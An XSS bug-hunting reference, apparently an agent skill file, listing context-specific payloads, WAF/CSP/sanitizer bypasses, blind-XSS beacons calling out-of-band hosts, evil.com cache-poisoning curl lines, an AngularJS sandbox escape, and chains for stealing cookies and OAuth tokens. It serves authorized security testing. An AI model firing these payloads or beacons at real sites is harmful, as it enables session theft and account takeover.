# hunt-xss · 参考

真实报告源自本仓库第二轮高价值案例（value_score≥8）。探针标记统一 `hxss9f3a2b`，PoC 用 `alert(document.domain)`。

## 按上下文的 payload

### HTML body
```
<script>alert(document.domain)</script>
<img src=x onerror=alert(document.domain)>
<svg onload=alert(document.domain)>
```

### 属性上下文（先闭合）
```
"><svg onload=alert(document.domain)>
' autofocus onfocus=alert(document.domain) x='
```
利用已有事件绑定（无需闭合标签）：注入 `onclick`/`onmouseover`（#227486、#396493）。

### JS 上下文
```
';alert(document.domain)//        </script><script>alert(document.domain)</script>
```

### URL / DOM
- `javascript:alert(document.domain)`（href/iframe src；Safari host 解析差异 #1238528）。
- `location.hash`/`search` → `innerHTML`/`document.write` sink。

## 绕过技巧（Bypasses）

- **SVG + XML 实体**使白名单/清理失效，注入 `onload`（#232174）。
- **iframe srcdoc** 加载外部脚本绕 CSP（#1342009）。
- **WAF 绕过**：`%u0022`→`"`（#227486）、大小写/换行/注释、`<svg/onload=`、事件属性无空格。
- **CSP 绕过**：JSONP 端点、`eval` + URL 片段（#921635）、AngularJS/Vue 模板表达式（原型污染→#986386）、白名单里的可控 JS。
- **属性注入 + 现有事件**：不注脚本，注 `onclick` 复用页面已绑定（#227486、#396493）。
- **富文本/Markdown sink**：`data-sourcepos`/emoji `name` 属性注入（#1398305）、SwaggerUI（#806571）。
- **Electron nodeIntegration**：XSS→RCE（#291539，桌面端）。

## Detection Patterns（怎么判，而非猜）

- **标记未编码**：`hxss9f3a2b<>"'` 原样出现在响应 = 有反射；看 `<`/`"`/`'` 哪些没被实体化，定可用上下文。
- **上下文定位**：标记落在 `<script>` 内 / 属性内 / body 内决定 payload。
- **DOM 型**：源码里 `innerHTML=`/`eval(`/`document.write(` 消费 `location.*` = DOM sink；用无头验证。
- **执行确认**：无头浏览器（Playwright）加载 PoC，`alert`/`console` 触发 = confirmed。纯文本反射不算。
- **存储型**：提交后在**另一个页面/账户视图**触发才算存储型。

## Real Reports（复现索引）

| 类型/绕过 | 报告 |
|---|---|
| SVG XML 实体 onload | 232174 |
| iframe srcdoc CSP 绕过 | 1342009 |
| WAF %u0022 + 属性事件 | 227486 / 396493 |
| javascript: host 解析 | 1238528 |
| CSP 绕过 eval/fragment | 921635 |
| 富文本 sink | 1398305 / 806571 |
| Electron→RCE | 291539 |

hunt 顺序：唯一标记探反射与编码 → 定上下文 → 该上下文最小 PoC → 被拦再上 WAF/CSP 绕过 → 无头确认执行。

## 更多真实案例（第三轮单例补充）

（来自第二轮单例、第三轮语义路由归入本类；仅列此前未收录的报告，作案例索引）

- **XSS**
  - #1955370 Rails redirect_to控制字符导致XSS
  - #390344 移动应用内浏览器渲染附件时共享会话导致 XSS
  - #982291 CSS url(cid://) 绕过 HTML 过滤器
  - #724153 事件处理器绕过script标签过滤实现存储XSS并读取本地文件
  - #259100 JSONP/频道消息通道投递未转义反射导致XSS
  - #1212067 上传文件名引号逃逸+JSONP绕过CSP导致存储XSS
  - #1087061 git配置email注入HTML属性导致存储XSS
  - #1758132 autolink 正则缺陷导致 DOM XSS
  - #429298 表情解析中 URL 未校验结合 jQuery 自动执行导致存储型 XSS
  - #1404804 XSS filter bypass via js-xss parsing difference combined with HMAC and clickjacking
  - #463915 Universal XSS via postMessage in browser extension
  - #217745 window.open javascript: URL 导致 XSS
  - #84601 未知文件类型上传结合浏览器嗅探和AppCache缓存投毒
  - #473950 模板字符串拼接导致 WebView XSS
- **XSS过滤绕过**
  - #132104 编辑模式与预览模式安全检查不一致导致 XSS
  - #1731349 选择器与取值对象不一致导致XSS注入
  - #526325 Wiki 层级链接语法转换绕过 XSS 过滤
  - #229735 模板占位符二次注入绕过过滤
  - #1518343 利用javascript:伪协议和注释符绕过URL白名单
  - #1167034 八进制编码绕过大小写转换过滤实现 XSS
  - #246794 安全处理的状态标记由输入数据控制导致转义禁用
- **协议行为利用**
  - #79348 协议处理器JavaScript注入
  - #723175 跨站事件泄漏（xsleaks）实现去匿名化
  - #276105 利用 IE 内容嗅探绕过 nosniff 头实现 XSS
  - #39658 反射文件下载（Reflected File Download）
- **框架行为利用**
  - #2138080 Electron contextBridge序列化异常绕过上下文隔离
  - #1805899 HTML Sanitizer 嵌套标签绕过（svg+style）
  - #1805893 不完整修复导致XSS绕过（CVE-2022-23520）
  - #949513 Active Storage Proxying 允许 inline 导致 XSS
- **DOM XSS**
  - #662083 pushState 路径遍历绕过 admin 前缀实现 DOM XSS
  - #2371019 postMessage监听器未编码avatar_url导致DOM XSS
- **XSS绕过**
  - #1327196 CSP 仅对 HTML 生效，对 image/svg+xml 不生效导致 XSS
  - #85488 Unicode 转义序列解析差异绕过 XSS 过滤
  - #171670 HTML5 实体绕过 xss_clean() 正则过滤
- **XSS WAF绕过**
  - #1760213 WAF 与服务器解析差异绕过（双引号插入）
- **模板注入**
  - #991713 阅读器模式模板注入导致数据窃取
  - #1736317 客户端模板注入（CSTI）导致XSS，结合编码绕过
- **XSS注入**
  - #425007 Open Graph 标签注入导致持久性 XSS
  - #633231 WordPress shortcode 函数副作用导致 XSS
- **跨组件攻击链**
  - #899964 Electron 中 XSS 升级为 RCE（覆盖 RegExp.prototype.test）
  - #1893186 跨组件CSP绕过实现XSS
- **XSS账户接管**
  - #2010530 Cookie 解析差异（空格分隔）导致 Cookie 走私，结合 XSS 实现账户接管
- **Flash XSS**
  - #134546 Flash XSS 利用 URL 解析差异、ES6 模板字符串和浏览器行为绕过多层过滤
- **XSS配置错误**
  - #1444682 Swagger-UI configUrl 加载 data: 协议导致 XSS
- **内容类型注入**
  - #78158 Flash Content-Type injection bypass
- **WebView UXSS**
  - #1436558 WebView JS桥接和字符串拼接导致UXSS
- **ESI注入+XSS**
  - #1073780 ESI 注入与 XSS 链式利用窃取 HttpOnly Cookie
- **XS-Leak**
  - #1089914 HTML video/audio 标签 fallback 行为实现 XS-Leak
- **CSP绕过**
  - #2279346 CSP绕过利用Angular库和nonce窃取
- **供应链注入**
  - #218872 git submodule URL注入XSS
- **点击劫持**
  - #85624 点击劫持绕过（嵌套 iframe 与 CSP2 兼容性）
- **类型混淆**
  - #49652 React children 类型混淆导致 XSS
- **XSS到RCE**
  - #263718 同源iframe脚本导致权限提升（XSS到RCE）
- **XSS与缓存利用**
  - #1533976 HTML注入结合DOMPurify gadget和浏览器缓存实现任意POST请求
- **浏览器扩展安全**
  - #389108 浏览器扩展 postMessage 处理不当导致任意请求带 cookie
- **CSS注入**
  - #386334 CSS 注入枚举 CSRF token 并组合 XSS
- **HTML注入**
  - #110578 HTML 注入利用 meta refresh 和单引号未转义绕过 CSP 窃取数据
- **参数解析差异**
  - #293689 HTTP 参数重复解析差异绕过签名
- **XSS组合链**
  - #632017 存储XSS与登录/登出CSRF组合链实现ATO
- **SOP绕过**
  - #358005 data: URI iframe 继承父 origin 绕过 SOP
- **隐私绕过**
  - #1668815 利用window.caches绕过隐私保护
- **注入**
  - #474262 模板字符串未转义导致 XSS
- **竞争条件**
  - #381356 客户端竞争条件+postMessage无源检查+data:URL钓鱼

<!-- supplementary-reference:start -->

---

## 补充参考资料

> 改编自 [elementalsouls/Claude-BugHunter](https://github.com/elementalsouls/Claude-BugHunter/tree/f2fbee552cee50e7154e843220fed447db42cd98)，按 CC BY 4.0 提供；许可与署名见 `licenses/Claude-BugHunter-CC-BY-4.0.txt` 与 `licenses/Claude-BugHunter-NOTICE.txt`。本节经过标题与引用适配，不表示原作者认可本项目。

### 来源 SKILL.md 正文

### Autonomous Testing Priority

**Verify reflection before claiming XSS — encoding is everything.**

Your payload must appear in the response body with angle brackets UNESCAPED. `<script>` is XSS. `&lt;script&gt;` is safe encoding — not vulnerable.

**Use a UNIQUE NUMERIC CANARY in your proof payload** — e.g. `<script>alert(91234)</script>` or `"><img src=x onerror=alert(91234)>`. Pick a distinctive 4+ digit number, not `alert(1)`. Practice pages are full of *example* payloads like `alert(1)`/`alert('XSS')` in their hint text; a unique number is how you tell YOUR reflected payload apart from the page's decoy examples. Proof = your `alert(<canary>)` shows up in the response with raw, unescaped angle brackets.

**Try these contexts in order:**

1. **Inline script injection** (works when HTML context allows new tags):
   ```
   <script>alert(CANARY)</script>
   ```
   Use whatever canary string your proof contract specifies. Confirmed when `<script>alert(CANARY)` appears literally (not HTML-encoded) in the response.

2. **Attribute event injection** (when `<` is filtered but attributes are injectable):
   ```
   " onmouseover="alert(CANARY)
   " onerror="alert(CANARY)
   " onload="alert(CANARY)
   ```

3. **URL/href context:**
   ```
   javascript:alert(CANARY)
   ```

**Distinguishing success from failure:**
- **Vulnerable:** response contains `<script>alert(` unescaped — browser would execute it
- **Filtered/safe:** response contains `&lt;script&gt;` or `&#x3C;script&#x3E;` — properly encoded
- **Blocked:** response is an error, or the reflected value is absent entirely

**For stored XSS:** inject into a field that other pages display (comments, usernames, ticket titles). Then fetch the rendering page and check for unescaped payload. The payload executes when any user views that page — higher severity than reflected.

---

### Crown Jewel Targets

XSS is high-value when it combines **privileged context + persistent delivery + scope escalation**. The highest payouts come from:

- **Admin panels and authenticated dashboards** (e.g., `*/admin`, `*/settings`) — attacker can hijack sessions with elevated privileges, exfiltrate tokens, or pivot to account takeover
- **Payment/financial flows** (`paypal.com`, checkout pages, currency converters) — XSS here enables credential harvesting and financial fraud at scale
- **Stored XSS in collaborative features** (wikis, markdown renderers, issue trackers, RDoc, labels, tags) — one payload infects every viewer, multiplying impact
- **SSO/signin pages** (e.g., `paypal.com/signin`) — XSS here is critical because it can steal auth tokens across the entire platform
- **Shared SaaS tenant surfaces** (`*.myshopify.com`, `api.collabs.*`) — XSS in one tenant's context can bleed across tenant boundaries
- **Help/documentation sites** (`help.shopify.com`) — lower severity individually, but often have looser sanitization and trusted user perception
- **SVG/file upload endpoints** — frequently bypasses CSP and sanitization simultaneously

**Asset types that pay most:** Main product domains > Admin subdomains > API endpoints > Marketing/help sites

---

### OOB-Or-It-Didn't-Happen Gate (Blind / Stored XSS)

For blind and stored XSS — claims require an out-of-band confirmation, the same as blind SSRF. The OOB receiver fires when the payload actually executes in a browser somewhere (an admin reviewing logs, a SOC analyst opening a ticket, an email rendering a stored payload).

#### What is NOT confirmation

- ASP.NET request validator rejected your `<` and returned a different status code → not XSS, that's WAF noise.
- Your payload appears in the response body URL-encoded or HTML-encoded → not XSS, that's correct output encoding.
- The form action attribute contains your payload string as `%22onclick%3D…` → not XSS, the browser does NOT decode URL encoding inside HTML attribute values; the `%22` stays as literal `%22` in the DOM.
- Your `<script>` tag appears in the response as `&lt;script&gt;` → not XSS, that's escaping.

#### What IS confirmation

- A request to your unique Collaborator subdomain (e.g., `bxss-err-<random>.<collab>.oastify.com`) arrives in the OOB listener after your payload was stored / reflected / queued.
- For stored XSS: the request arrives **hours or days later** when an admin views the affected resource. Plant payloads early in the engagement and keep the listener open.
- The User-Agent of the firing request is a browser (Mozilla/Chrome), not the server's own backend HTTP client.

#### Where to plant blind-XSS beacons

Any field whose value might be viewed in an admin UI / log viewer / email / report later:
- Error messages (`?ErrorMessage=<svg onload=fetch('//bxss-<tag>.<collab>/x')>`)
- Auth-flow source params (`?Source=`, `?ReturnUrl=`)
- Login form username field (admin may view audit logs of failed logins)
- User-Agent header (some SOC consoles render UA as HTML)
- Referer header (some analytics dashboards render Referer as HTML)
- Email addresses on registration / contact forms
- File-upload filenames

**Always sub-tag the Collaborator subdomain by sink** so callbacks identify which field fired.

**Lesson from a authorized engagement:** 10 blind-XSS Collaborator beacons planted across `ErrorMessage`, `Source`, the Authentication.asmx username field, User-Agent header, Referer header, and request paths. Zero callbacks over a 10-minute polling window. Conclusion: the SharePoint SOC views logs / errors in tooling that does not render HTML, AND the ASP.NET request validator blocks `<` in query strings before the payload reaches storage. Stored-XSS claim correctly retracted.

#### Blind-XSS tradecraft — recon-first, then execute

Decouple *"did it fire / where"* from *"did JS run."* Send a bare image beacon FIRST, read what comes back, then append the exec payload.

1. **Ping-back as a recon step, not the payload.** First inject only `<img src=//OOB>` (protocol-relative). Two signals land before you ever try to run JS: (a) the injection point renders your markup at all, and (b) the request's `Referer` plus any CSP report tells you *where* it fired. Confirm the point, harvest context, *then* escalate to execution.

2. **Leak the firing-page URL with `referrerpolicy="unsafe-url"`.** On an internal dashboard, `onerror=` JS is often CSP-blocked but the image still loads. Set `<img src=//OOB referrerpolicy="unsafe-url">` on your *own* tag — the ping-back then carries the full internal URL in `Referer`, enough to prove "this fires on an internal admin panel" and get it triaged even with script blocked. (The repo otherwise treats `Referrer-Policy` only as a missing-hardening-header concern; setting it offensively on your own payload is the inversion.)

3. **Dangling / unclosed tag to defeat a server-side filter.** A naive sanitizer trips on a *complete*, recognized tag (`<img ...>`, a closed element) and misses an unterminated one. `<svg/onload=import('//OOB') x=` left unclosed vacuums everything after it into the `x=` attribute; the filter never sees a finished tag, the browser still parses and fires. Distinct primitive from mXSS and svg+style — try it whenever a *closed* tag gets filtered but an open one might not.

4. **Leak the CSP itself when `onerror` is blocked.** You confirmed injection (image pinged) but script is CSP-blocked, and you need the policy to pick a bypass. Induce the page to hand you its merged policy: return `Content-Security-Policy-Report-Only` / `Link` headers in your beacon response to trigger a CSP report POST to your `report-uri` / `report-to` endpoint. SVG has clean primitives here (it builds its own XML DOM). The report body carries the policy (multiple policies combine to the strictest union) — now you know `script-src` and the allowlisted origins, and can choose the landing vector. This repo otherwise covers only CSP *bypass*, never leaking the policy; this is the missing recon half.

5. **CSP-friendly callbacks + the mega-payload.** Dodge scheme filters with protocol-relative `//OOB` and bare `https:OOB`. Stack multiple OOB sinks in one payload — `img-src`, `font-src`, `style`, `link` — so *something* fires whatever the policy allows. Under a character limit, split one payload across two injection points/pages.
   - **Scope caveat:** landing a callback inside the target's CSP by registering an allowlist-*looking* domain (a `googleapis`/`script.google.com` look-alike) is typosquat-adjacent — only do it with assets you legitimately control or the program explicitly permits; otherwise use an in-scope OOB host.

> Provenance: public blind-XSS tradecraft (conference/podcast discussion of real bug-bounty-live-event findings), reproduced against your own target. Cite the technique, not these notes, in a report — your live PoC is the evidence.

---

### Attack Surface Signals

**URL Patterns:**
```
/admin*
/settings*
/wiki*
/reports*
?utm_source=
?redirect=
?q=
?search=
?callback=
?return_url=
/render*
/preview*
/documentation*
```

**Response Headers (weak defense signals):**
```
Content-Type: text/html (without nosniff)
Content-Security-Policy: (absent or using unsafe-inline)
Content-Type: image/svg+xml (CSP often not applied)
X-XSS-Protection: 0
```

**JS Patterns in source that signal DOM XSS:**
```javascript
document.write(
innerHTML =
location.hash
location.search
location.href
document.referrer
eval(
setTimeout(string,
setInterval(string,
$.html(
$(location
```

**Tech Stack Signals:**
- Rails applications using `html_safe`, `raw`, `translate`, Action Text, or ActionView sanitize helpers
- GitLab/GitHub markdown pipelines (Banzai, Kramdown, RDoc, Kroki)
- Applications allowing SVG uploads or rendering
- Sites using `style` tag in allowlists
- Kroki/Mermaid/PlantUML diagram rendering endpoints
- Cache layers in front of authenticated pages (cache poisoning vector)

---

### Step-by-Step Hunting Methodology

1. **Map all reflection points** — Spider the target and identify every place user input appears in HTML output. Prioritize: URL parameters, form fields, HTTP headers (User-Agent, Referer), file upload names/contents, and API response fields rendered in UI.

2. **Classify by type** — Determine if each reflection is Reflected (URL param → response), Stored (database → later rendering), or DOM-based (JS reads URL/storage → DOM sink). Each requires different payload delivery.

3. **Probe sanitizer behavior** — Send harmless canary strings first: `aaa"bbb'ccc<ddd` to determine which characters are escaped. Observe if output is in HTML context, attribute context, JS context, or URL context.

   **Marker Discipline:** When choosing canary strings, they MUST be unique random alphanumeric strings (8+ chars, no English words, no protocol keywords). Bad markers: `test`, `marker`, `evil`, `attacker`, `payload`, `javascript`, `script`. Good markers: `cpmark987abc`, `x4hd2k9pq`, `__ZZ_MARKER_<random>_ZZ__`. Before claiming reflection, search the baseline (no-marker) response for the marker — if it appears naturally in the page (e.g., the word `javascript` is in every page's help-link hrefs), it's a false-positive trap and you need a different marker. This single check catches 80% of false-positive reflection reports.

4. **Test allowlisted tag combinations** — If a sanitizer is in use, probe for dangerous tag combos: `<math>+<style>`, `<svg>+<style>`, `<iframe srcdoc>`, `<style>` with expressions.

5. **Hunt SVG and file upload vectors** — Upload SVG files containing `<script>` tags. Check Content-Type response header. Test if CSP applies to SVG responses separately.

6. **Test markdown/documentation renderers** — In wiki, README, or doc fields, try: `[text](javascript:alert(1))`, inline HTML injection, Kroki/Mermaid payloads, RDoc `link:javascript:` syntax.

7. **Check redirect parameters** — Test `?redirect=javascript:alert(1)` and `?return_url=//evil.com` — look for single-click XSS via improper redirect sanitization.

8. **Probe UTM and analytics parameters** — `utm_source`, `utm_medium`, `utm_campaign` are often reflected without sanitization on marketing pages.

9. **Test CSP bypass opportunities** — If CSP is present, look for: JSONP endpoints on allowed domains, `unsafe-inline` in style-src, SVG that bypasses script-src, script gadgets on whitelisted CDNs.

10. **Attempt stored XSS in profile/metadata fields** — Username, bio, tag names, label colors, organization names — these render in many contexts and often have weaker validation.

11. **Check cache poisoning** — Test if reflected XSS payloads can be cached and served to other users (especially on CDN-fronted pages), transforming reflected XSS into stored-equivalent.

12. **Validate in target browser** — Always confirm in a real browser before reporting. Many payloads echo back in Burp but fail to execute in a real browser due to CSP, output encoding, framework auto-escaping, context mismatch, WAF normalization, or browser HTML-parsing differences. (Note: Chrome's XSS Auditor was removed in Chrome 78 / Oct 2019 and no shipping browser has one — never attribute a failed PoC to an "XSS auditor".)

---

### Payload & Detection Patterns

**Basic context probing:**
```html
aaa"bbb'ccc<ddd>eee`fff
```

**Reflected XSS — URL parameter baseline:**
```
?q=<script>alert(document.domain)</script>
?q="><script>alert(1)</script>
?utm_source=<svg onload=alert(1)>
?redirect=javascript:alert(document.domain)
```

**Attribute context escapes:**
```html
" onmouseover="alert(1)
' onmouseover='alert(1)
`onmouseover=alert(1)
```

**SVG-based (CSP bypass):**
```html
<svg xmlns="http://www.w3.org/2000/svg">
  <script>alert(document.domain)</script>
</svg>
```

**Sanitizer bypass — math+style combo:**
```html
<math><style><img src=x onerror=alert(1)></style></math>
```

**Sanitizer bypass — svg+style combo:**
```html
<svg><style><img src=x onerror=alert(1)></style></svg>
```

**Markdown/RDoc javascript: link:**
```markdown
[Click me](javascript:alert(document.domain))
```

**Kroki/diagram injection:**
```
```kroki
plantuml
@startuml
:<script>alert(1)</script>;
@enduml
```
```

**DOM XSS via hash/search:**
```javascript
// In browser console to test sink
location.hash = '#"><img src=x onerror=alert(1)>'
location.href = 'https://target.com/page#<script>alert(1)</script>'
```

**Grep patterns for source review:**
```bash
# Find dangerous sinks in JS
grep -rn "innerHTML\|document\.write\|eval(\|setTimeout(\|location\.hash\|location\.search" --include="*.js"

# Find unsafe Rails helpers
grep -rn "html_safe\|raw(\|sanitize\|translate" --include="*.erb" --include="*.rb"

# Find reflected params in responses
grep -i "utm_source\|utm_medium\|redirect\|return_url\|callback\|next" --include="*.html" -r
```

**Curl to detect reflection:**
```bash
curl -sk "https://target.com/search?q=XSSCANARY" | grep -i "XSSCANARY"
curl -sk "https://target.com/page?utm_source=XSSCANARY" | grep -i "XSSCANARY"
```

**Cache poisoning test:**
```bash
# Send payload then fetch with clean session to see if cached
curl -sk "https://target.com/page?param=<script>alert(1)</script>" -H "X-Forwarded-Host: evil.com"
curl -sk "https://target.com/page" | grep -i "evil.com"
```

---

### Common Root Causes

1. **Trusting `html_safe` in Rails** — Developers mark strings as safe after partial sanitization, or chain `.html_safe` on user-supplied data without full sanitization.

2. **Allowlist sanitizers with dangerous tag combinations** — Allowing `style` alongside `math` or `svg` creates mXSS (mutation XSS) opportunities even when individual tags seem harmless.

3. **Third-party rendering pipelines** — Markdown-to-HTML pipelines (Banzai, Kramdown, Kroki) introduce XSS when diagram/rendering engines aren't sandboxed and output isn't re-sanitized.

4. **Reflecting URL parameters without encoding** — UTM params, redirect URLs, and search terms are reflected in page HTML or JS without proper HTML-encoding, especially on marketing/help pages that are treated as lower-security.

5. **SVG treated as non-script content** — Developers apply CSP to HTML responses but forget that `image/svg+xml` responses can execute JavaScript and often aren't covered by the same CSP header.

6. **Incomplete sanitizer patches** — CVE-patched sanitizers are bypassed by slight variations (e.g., CVE-2022-32209's incomplete fix demonstrates that sanitizer logic is difficult to get right, creating bypass chains).

7. **`javascript:` scheme not blocked in href/src** — Link renderers (RDoc, Markdown) fail to block `javascript:` URLs in href attributes, treating them as valid external links.

8. **Cache layers storing authenticated user input** — CDN or reverse proxy caches store responses containing user-controlled XSS payloads, serving them to subsequent unauthenticated users.

9. **File upload without Content-Type enforcement** — Accepting SVG or HTML files and serving them without forcing `Content-Disposition: attachment` or overriding Content-Type.

10. **Translation helper XSS** — Rails `translate`/`t()` helper marks translation strings as HTML-safe and interpolates user input, enabling injection through locale keys.

---

### Bypass Techniques

**CSP Bypass:**
- SVG uploads bypass script-src because `image/svg+xml` responses may not inherit the page's CSP
- Find JSONP endpoints on whitelisted domains (`*.googleapis.com`, `*.cloudflare.com`)
- Use `<base>` tag injection to redirect script sources
- Exploit `unsafe-eval` or `unsafe-inline` in style-src to execute CSS-based attacks
- `<link rel=preload>` or `<meta http-equiv>` gadgets to bypass strict policies

**Sanitizer Bypasses:**
- **mXSS (Mutation XSS):** Inject HTML that's safe when parsed by sanitizer but mutates when re-parsed by browser (e.g., `<math><style><img onerror=...>`)
- **Tag combination attacks:** `<svg>` + `<style>` or `<math>` + `<style>` create parsing ambiguity
- **Attribute quoting variations:** `onmouseover=alert(1)` without quotes, backtick delimiters
- **HTML entity encoding:** `&#106;avascript:` or `&#x6A;avascript:` in href values
- **Protocol variations:** `javascript:`, `vbscript:`, `data:text/html`

**Filter Evasion:**
```html
<!-- Case variation -->
<ScRiPt>alert(1)</ScRiPt>
<!-- Null bytes (legacy/weak — null bytes rarely survive modern HTTP/HTML parsing; low success, don't rely on it) -->
<scr\x00ipt>alert(1)</scr\x00ipt>
<!-- Tag breaking -->
<svg/onload=alert(1)>
<!-- Event handler alternatives -->
<body onpageshow=alert(1)>
<input autofocus onfocus=alert(1)>
<details open ontoggle=alert(1)>
```

**WAF Bypass:**
```javascript
// Obfuscated payloads
<svg onload=eval(atob('YWxlcnQoMSk='))>
// String splitting
<script>ale\u0072t(1)</script>
// HTML5 event handlers that WAFs miss
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>
```

**Redirect-based XSS bypass:**
```
?next=javascript://%0aalert(1)
?next=javascript&colon;alert(1)
?redirect=//evil.com/%0d%0a%0d%0a<script>alert(1)</script>
```

**AngularJS client-side template injection (CSTI) & sandbox escapes:**
- *Detect:* the page uses AngularJS (look for `ng-app`/`ng-controller` attributes, `angular.js`/`angular.min.js`, or `{{ }}` interpolation). Probe a reflected param with `{{7*7}}` — if it renders `49` (not the literal text), the value is evaluated as an Angular expression. Always drive the `browser` tool so the expression actually evaluates.
- *Execute JS by escaping the sandbox* (technique depends on the AngularJS version):
  - Common: `{{constructor.constructor('alert(1)')()}}` or `{{$eval.constructor('alert(1)')()}}`.
  - **Hard variant — `$eval` unavailable AND string literals disallowed:** overwrite `String.prototype.charAt` (this disables the sandbox's per-character string checks), then use the `orderBy` filter with `String.fromCharCode` to build your JS with no quotes at all. Payload structure (fill in the placeholders yourself):
    ```
    ?PARAM=1&toString().constructor.prototype.charAt=[].join;[1]|orderBy:toString().constructor.fromCharCode(CODES)=1
    ```
    - `PARAM` = the reflected parameter you found.
    - `CODES` = the comma-separated character codes of the JavaScript you want to run — **compute these yourself** (e.g. encode `x=alert(1)` by converting each character to its char code). `toString()` produces a string without quotes; `[].join` replaces `charAt`; `orderBy` invokes the filter; `fromCharCode(CODES)` rebuilds your payload from the codes.
- Applies to **legacy AngularJS (<1.6)** only; modern frameworks (Angular 2+, React, Vue) are not affected.

---

### Gate 0 Validation

Before writing the report, answer all three:

1. **What can the attacker DO right now?**
   The attacker must demonstrate a concrete action: execute JavaScript in victim's browser session on the target domain, steal session cookies/tokens, perform actions as the victim, or exfiltrate sensitive data. "Alert box appears" is not sufficient — state what the alert box *represents* in terms of access (e.g., "I can read `document.cookie` which contains the auth token used for all admin API calls").

2. **What does the victim LOSE?**
   The victim must lose something real: session control (account takeover), sensitive data (cookies, CSRF tokens, PII), money (financial action performed without consent), or trust (credential phishing via DOM manipulation). If the victim is an unauthenticated user on a public page with no session, quantify what *that* user's browser is exposed to.

3. **Can it be reproduced in 10 minutes from scratch?**
   You must have a self-contained PoC URL or step sequence that any reviewer can follow without prior setup. The payload must fire in a current browser (Chrome/Firefox latest) without special configuration. If it only works in outdated browsers or requires the victim to have a specific extension installed, it likely won't be accepted.

---

### Real Impact Examples

**Scenario 1 — Stored XSS via Cache Poisoning on Sign-In Page**
An attacker discovered that a major payment platform's sign-in page reflected user-controlled input and was cached by the CDN layer. By sending a crafted request that poisoned the cache, the attacker transformed a reflected XSS into a stored-equivalent that fired for every user visiting the login page. Impact: mass credential harvesting at scale — every user who visited the sign-in page would have their credentials captured. The bypassed CSP made remediation require both code fixes and cache purging.

**Scenario 2 — Stored XSS via Diagram Rendering in Wiki**
A developer platform's wiki feature integrated a third-party diagram rendering service (Kroki). An attacker crafted a malicious diagram payload that, when rendered, executed arbitrary JavaScript in the context of any user viewing the wiki page. Because wikis are shared across team members including project owners and admins, the payload could silently exfiltrate OAuth tokens and perform administrative actions on behalf of every viewer — effectively achieving organization-level account takeover from a single stored payload.

**Scenario 3 — Sanitizer Bypass via Label Color Field with CSP Bypass**
A project management platform patched an XSS vulnerability in label color fields but the fix was incomplete. A researcher found that by combining the `style` tag allowlist with specific tag nesting (`svg>style`), the sanitizer's output mutated when parsed by the browser, executing injected JavaScript. The payload also bypassed the platform's Content Security Policy because the injection occurred in an allowlisted inline style context. Impact: any user with label-creation permissions (often all project members) could inject persistent XSS that triggered for every project visitor, enabling cross-user session theft within the same project namespace.

---

### Chains & Compositions (Senior Hunting)

XSS as a standalone finding gets paid at Low-Medium on mature programs. Real payouts cluster around chains that convert JS execution into account takeover, mass-victim impact, CSP bypass, or token exfil. The composition skill is *"what does my XSS unlock once it executes?"* — and the answer is always something beyond `alert(1)`.

#### Chain 1 — Reflected XSS + Cache Poisoning → Persistent Stored XSS at CDN Scale (Kettle-class)

- **A.** Identify a reflected XSS where the vulnerable input lands in the response body and the response is cacheable (`Cache-Control: public, max-age=…`).
- **B.** Identify an unkeyed input that influences the cached body — typically `X-Forwarded-Host`, `X-Original-URL`, an unkeyed cookie, or a parameter stripped from the cache key but reflected in the body.
- **C.** Send a single request with the XSS payload via the unkeyed input. Cache stores the poisoned response. Every subsequent CDN-edge visitor receives it for the full TTL.
- **Impact:** Self-inflicted reflected XSS becomes persistent stored XSS affecting every visitor in the affected geo until cache expires. No per-victim interaction required.
- **Real shape:** Glassdoor reflected→stored XSS via cache poisoning, H1 #1424094 (2021-2022); Kettle "Practical Web Cache Poisoning" research. Cross-refs `hunt-cache-poison` Disclosed Report Citation #4.

#### Chain 2 — Self-XSS + CSRF Trigger → Effective Stored XSS → ATO

- **A.** Confirm self-XSS in a profile field (`bio`, `display_name`, `signature`) — payload only executes when the same logged-in user views their own profile.
- **B.** Find a CSRF-vulnerable endpoint that mutates that field (no anti-CSRF token, or `text/plain` enctype bypass).
- **C.** Craft attacker-hosted page that submits the CSRF form setting `bio` to the XSS payload. Victim visits attacker page → CSRF fires → victim's profile updated → victim's next visit to their own profile executes attacker JS.
- **Impact:** Self-XSS that "doesn't pay" becomes ATO. The payload runs in the victim's authenticated session — extract cookie, force email change via XHR, password reset → full ATO.
- **Real shape:** Multiple H1 disclosures 2019-2023 across social platforms. Cross-refs `hunt-csrf` step 7 (form-based CSRF on profile mutation).

#### Chain 3 — DOM XSS on /signin or /oauth Callback → Fragment Token Capture → ATO

- **A.** Find DOM XSS on a `/signin`, `/oauth/callback`, or `/auth/return` page — typically `document.location.hash` parsed into the DOM without escaping.
- **B.** OAuth-implicit-flow callbacks frequently land tokens in the URL fragment (`#access_token=...`). The fragment is NOT sent to the server; only the browser sees it.
- **C.** XSS payload reads `document.location.hash`, base64-encodes it, exfils via `Image()` to attacker domain. Attacker now holds the OAuth access token.
- **Impact:** Cross-platform ATO. The access token typically grants API scope to Facebook/Google/Microsoft user data; some implementations use the token directly as the session.
- **Real shape:** Detectify "Dirty Dancing" multi-vendor OAuth token leakage (F. Rosén, 2022); Zoom OAuth chained ATO $15,000 (H1 / Harel Security, 2024). Cross-refs `hunt-oauth` Disclosed Report Citation #19 and #20.

#### Chain 4 — SVG Upload XSS + CSP Bypass → JS Execution on Trusted Origin → Cookie/Token Theft

- **A.** Identify a file-upload feature that accepts `image/svg+xml`. SVG files are XML and can contain `<script>` tags — many sanitisers process PNG/JPG but pass SVG through unmodified.
- **B.** CSP frequently applies to HTML responses but NOT to `image/svg+xml` responses. The SVG executes JS in the context of whichever origin serves it.
- **C.** If the SVG is served same-origin (common when uploads go to `target.com/uploads/<sha>.svg`), the executing JS has full session-cookie access and can call any same-origin API.
- **Impact:** Stored XSS on the trusted origin without going through any reflected/stored content vector — bypasses CSP entirely; pulls session cookies, calls password-change endpoints, ATO.
- **Real shape:** Multiple disclosed cases across SaaS uploaders; cross-refs `hunt-file-upload` SVG section and `hunt-xxe` Disclosed Report Citation #3 and #4 (Zivver/Lab45 SVG-upload chains).

#### Chain 5 — postMessage XSS + Origin Check Bypass → Cross-Origin Token Exfil → ATO

- **A.** Identify a `window.addEventListener('message', handler)` where `handler` does NOT check `event.origin` (or checks it with a `indexOf`/`endsWith` that fails on `target.com.attacker.com`).
- **B.** Attacker page opens `target.com` in a popup or iframe. Once loaded, sends a `postMessage` payload that the handler evals, processes as XSS, or uses to extract `document.cookie`.
- **C.** Handler executes in `target.com` context; response is `postMessage`'d back to attacker page via `event.source.postMessage(stolenData, '*')`.
